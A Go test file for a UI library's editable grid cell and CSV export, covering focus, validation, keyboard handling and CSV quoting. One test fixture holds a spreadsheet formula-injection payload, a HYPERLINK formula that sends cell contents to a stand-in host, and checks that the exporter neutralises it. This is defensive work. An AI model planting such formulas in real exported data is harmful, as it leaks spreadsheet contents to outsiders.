package ui_test

import (
	"strings"
	"testing"

	"github.com/soproui/sopro/core"
	"github.com/soproui/sopro/dom"
	"github.com/soproui/sopro/reactive"
	"github.com/soproui/sopro/ui"
)

func focused(t *testing.T) dom.Node {
	t.Helper()
	n, ok := dom.ActiveElement()
	if !ok {
		t.Fatal("nothing has the focus")
	}
	return n
}

func TestEditCell(t *testing.T) {
	var got []string
	n := render(t, ui.EditCell("Ana", func(v string) string {
		if v == "" {
			return "A name is required"
		}
		got = append(got, v)
		return ""
	}).Label("Name of row 1"))
	button := first(t, n, "sopro-editcell-value")
	if button.Text() != "Ana" || button.Attr("aria-label") != "Name of row 1: Ana" || button.Attr("type") != "button" {
		t.Fatalf("cell = %s", n.HTML())
	}

	// A click opens a field with the value, which takes the focus.
	button.Click()
	input := first(t, n, "sopro-editcell-input")
	if input.Prop("value") != "Ana" || input.Attr("aria-label") != "Name of row 1" || !focused(t).Equal(input) {
		t.Fatalf("field = %s", n.HTML())
	}
	if len(n.ByClass("sopro-editcell-value")) != 0 {
		t.Fatal("the value is still shown beside the field")
	}

	// A value that is not accepted keeps the field open, with the reason.
	input.Dispatch("keydown", dom.Event{KeyName: "Enter", TargetValue: ""})
	if input.Attr("aria-invalid") != "true" || first(t, n, "sopro-editcell-error").Text() != "A name is required" {
		t.Fatalf("after a refused value: %s", n.HTML())
	}

	// Enter stores it and gives the focus back to the value.
	input.Dispatch("keydown", dom.Event{KeyName: "Enter", TargetValue: "Bia"})
	button = first(t, n, "sopro-editcell-value")
	if len(got) != 1 || got[0] != "Bia" || button.Text() != "Bia" || !focused(t).Equal(button) {
		t.Fatalf("after Enter: stored %v, %s", got, n.HTML())
	}
	if first(t, n, "sopro-editcell-error").Text() != "" {
		t.Fatal("the reason is still shown")
	}

	// F2 opens it too; Escape gives up, and the same value stores nothing.
	prevented := false
	button.Dispatch("keydown", dom.Event{KeyName: "F2", DefaultPrevented: &prevented})
	input = first(t, n, "sopro-editcell-input")
	input.Dispatch("keydown", dom.Event{KeyName: "Escape", TargetValue: "Caio"})
	if len(got) != 1 || first(t, n, "sopro-editcell-value").Text() != "Bia" {
		t.Fatalf("after Escape: stored %v, %s", got, n.HTML())
	}
	first(t, n, "sopro-editcell-value").Click()
	first(t, n, "sopro-editcell-input").Dispatch("blur", dom.Event{TargetValue: "Bia"})
	if len(got) != 1 || len(n.ByClass("sopro-editcell-input")) != 0 {
		t.Fatalf("after leaving with the same value: stored %v, %s", got, n.HTML())
	}

	// Leaving the field stores what was typed.
	first(t, n, "sopro-editcell-value").Click()
	first(t, n, "sopro-editcell-input").Dispatch("blur", dom.Event{TargetValue: "Caio"})
	if len(got) != 2 || got[1] != "Caio" || first(t, n, "sopro-editcell-value").Text() != "Caio" {
		t.Fatalf("after leaving: stored %v, %s", got, n.HTML())
	}
}

func TestEditCellOptions(t *testing.T) {
	stored := ""
	n := render(t, ui.EditCell("p", func(v string) string { stored = v; return "" }).
		Options(ui.Option{Value: "p", Label: "Pending"}, ui.Option{Value: "d", Label: "Done"}).End())
	if !n.HasClass("is-end") || first(t, n, "sopro-editcell-value").Text() != "Pending" {
		t.Fatalf("cell = %s", n.HTML())
	}
	first(t, n, "sopro-editcell-value").Click()
	sel := first(t, n, "sopro-editcell-input")
	if !strings.HasPrefix(sel.HTML(), "<select") || len(sel.ChildNodes()) != 2 || !sel.ChildNodes()[0].HasAttr("selected") {
		t.Fatalf("field = %s", sel.HTML())
	}
	sel.Dispatch("keydown", dom.Event{KeyName: "Enter", TargetValue: "d"})
	if stored != "d" || first(t, n, "sopro-editcell-value").Text() != "Done" {
		t.Fatalf("stored %q, %s", stored, n.HTML())
	}
}

// A grid draws a row again when its value changes: the cell that takes the
// place of the edited one takes the focus.
func TestEditCellInGrid(t *testing.T) {
	rows := reactive.NewSignalFunc(gridRows(1, 2), nil)
	rename := func(id int) func(string) string {
		return func(v string) string {
			next := append([]gridRow(nil), rows.Get()...)
			for i := range next {
				if next[i].ID == id {
					next[i].Name = v
				}
			}
			rows.Set(next)
			return ""
		}
	}
	n := render(t, ui.DataGrid(rows, func(r gridRow) int { return r.ID },
		ui.GridColumn[gridRow]{Title: "Name", Cell: func(r gridRow) core.Component {
			return ui.EditCell(r.Name, rename(r.ID)).Label("Name")
		}},
	))
	cells := n.ByClass("sopro-editcell-value")
	cells[1].Click()
	first(t, n, "sopro-editcell-input").Dispatch("keydown", dom.Event{KeyName: "Enter", TargetValue: "Zeca"})
	cells = n.ByClass("sopro-editcell-value")
	if len(cells) != 2 || cells[1].Text() != "Zeca" || rows.Get()[1].Name != "Zeca" {
		t.Fatalf("after the edit: %s", n.HTML())
	}
	if !focused(t).Equal(cells[1]) {
		t.Fatalf("the focus is on %s", focused(t).HTML())
	}
}

// What a spreadsheet would run as a formula is exported as text.
func TestCSVFormulas(t *testing.T) {
	type entry struct{ note, amount, sum string }
	rows := []entry{
		{"=HYPERLINK(\"http://evil.example?\"&A1)", "-12,50", "=B2*2"},
		{"+5511999990000", "+3.5", "=B3*2"},
		{"-1+1", "-", "=B4*2"},
		{"@SUM(A1)", "1-2", "=B5*2"},
		{"\tTab", "", "=B6*2"},
	}
	got := ui.CSVWith(";", rows,
		ui.CSVColumn[entry]{Title: "=Note", Value: func(e entry) string { return e.note }},
		ui.CSVColumn[entry]{Title: "Amount", Value: func(e entry) string { return e.amount }},
		ui.CSVColumn[entry]{Title: "Double", Value: func(e entry) string { return e.sum }, Raw: true},
	)
	want := "'=Note;Amount;Double\r\n" +
		"\"'=HYPERLINK(\"\"http://evil.example?\"\"&A1)\";-12,50;=B2*2\r\n" +
		"+5511999990000;+3.5;=B3*2\r\n" +
		"'-1+1;'-;=B4*2\r\n" +
		"'@SUM(A1);1-2;=B5*2\r\n" +
		"'\tTab;;=B6*2\r\n"
	if got != want {
		t.Fatalf("CSV:\n got %q\nwant %q", got, want)
	}
}

func TestCSV(t *testing.T) {
	type item struct {
		Name string
		Qty  string
	}
	cols := []ui.CSVColumn[item]{
		{Title: "Name", Value: func(i item) string { return i.Name }},
		{Title: "Qty", Value: func(i item) string { return i.Qty }},
	}
	rows := []item{{"Plain", "1"}, {`Say "hi", twice`, "2"}, {"Two\nlines", "3"}, {" padded", "1,5"}}
	want := "Name,Qty\r\nPlain,1\r\n\"Say \"\"hi\"\", twice\",2\r\n\"Two\nlines\",3\r\n\" padded\",\"1,5\"\r\n"
	if got := ui.CSV(rows, cols...); got != want {
		t.Fatalf("CSV = %q", got)
	}
	want = "Name;Qty\r\nPlain;1\r\n\"Say \"\"hi\"\", twice\";2\r\n\"Two\nlines\";3\r\n\" padded\";1,5\r\n"
	if got := ui.CSVWith(";", rows, cols...); got != want {
		t.Fatalf("CSVWith = %q", got)
	}
	if got := ui.CSV[item](nil, cols...); got != "Name,Qty\r\n" {
		t.Fatalf("no rows: %q", got)
	}

	dom.Reset()
	ui.DownloadCSV("items.csv", "Name\r\nAção\r\n")
	files := dom.Downloads()
	if len(files) != 1 || files[0].Name != "items.csv" || files[0].MIME != "text/csv;charset=utf-8" || files[0].Content != "\xEF\xBB\xBFName\r\nAção\r\n" {
		t.Fatalf("downloads = %q", files)
	}
}
